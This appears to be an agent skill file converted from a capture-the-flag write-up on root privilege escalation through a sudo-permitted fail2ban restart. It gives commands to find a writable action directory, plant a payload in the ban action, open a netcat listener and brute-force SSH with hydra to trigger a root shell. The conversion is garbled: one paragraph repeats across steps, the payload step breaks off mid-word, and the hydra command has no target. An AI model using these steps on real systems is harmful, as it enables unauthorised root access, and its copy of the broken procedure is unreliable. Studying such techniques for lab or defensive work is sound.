---
id: challenge-sudo-fail2ban-privilege-escalation-a2d351
name: sudo fail2ban privilege escalation
description: Fail2ban is an intrusion prevention software framework. It prevents against brute force attacks.
category: pwn
triggers: [sudo fail2ban privilege escalation, general, unknown, sudo, fail2ban, privilege, escalation]
tools: [netcat, file, hydra]
artifacts: [.conf, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-9ee8d0fc0313
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo fail2ban privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-9ee8d0fc0313.json` (`TECH-1AEBF1C4DFEDC1D0`)
**Source validation:** `imported`

## When to use

- sudo fail2ban privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute "fail2ban" as root, we can gain access to privileges by modifying the configuration file. We need to check if the config file is writable. Look inside of "/etc/fail2ban/jail.conf" to know more about how fail2ban is configured.

```bash
sudo -l

(root) NOPASSWD: /etc/init.d/fail2ban restart
```

### 2. Investigation (command 2)

If we can execute "fail2ban" as root, we can gain access to privileges by modifying the configuration file. We need to check if the config file is writable. Look inside of "/etc/fail2ban/jail.conf" to know more about how fail2ban is configured.

```bash
find /etc -writable -ls 2>/dev/null

4 drwxrwx--- 2 root security  4096 Oct 16 08:57 /etc/fail2ban/action.d
```

### 3. Investigation (command 3)

If we can execute "fail2ban" as root, we can gain access to privileges by modifying the configuration file. We need to check if the config file is writable. Look inside of "/etc/fail2ban/jail.conf" to know more about how fail2ban is configured.

```bash
less /etc/fail2ban/jail.conf

# ---------------------------------------------

# output

...
# "bantime" is the number of seconds that a host is banned.
bantime  = 10s

# A host is banned if it has generated "maxretry" during the last "findtime"
# seconds.
findtime  = 10s

# "maxretry" is the number of failures before a host get banned.
maxretry = 5
...
```

### 4. 1. Modify the Configuration File

For privilege escalation, we need to update the "iptables-multiport.conf". Specifically, insert a payload to one of the following values. actionstart actionstop actioncheck actionban actionunban Here update the value of actionban which triggers ban on multiple login attempts. Method 1 Copy iptables-multiport.conf to the current user's home directory. ls -al /etc/fail2ban/action.d/iptables-multiport.conf copy this file into the home directory for editing the content cp /etc/fail2ban/action.d/ipta

```bash
sudo /etc/init.d/fail2ban restart
```

### 5. 2. Trigger the Action

Start a listener in local machine. Try to login with the wrong passwords multiple times until we will get banned. So that to, hydra is useful. After a short time, you will get a root shell via listener.

```bash
nc -lvnp 4444
```

### 6. 2. Trigger the Action (command 2)

Start a listener in local machine. Try to login with the wrong passwords multiple times until we will get banned. So that to, hydra is useful. After a short time, you will get a root shell via listener.

```bash
hydra -l root -P passwords.txt  ssh
```

## Placeholders to review

`NOPASSWD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
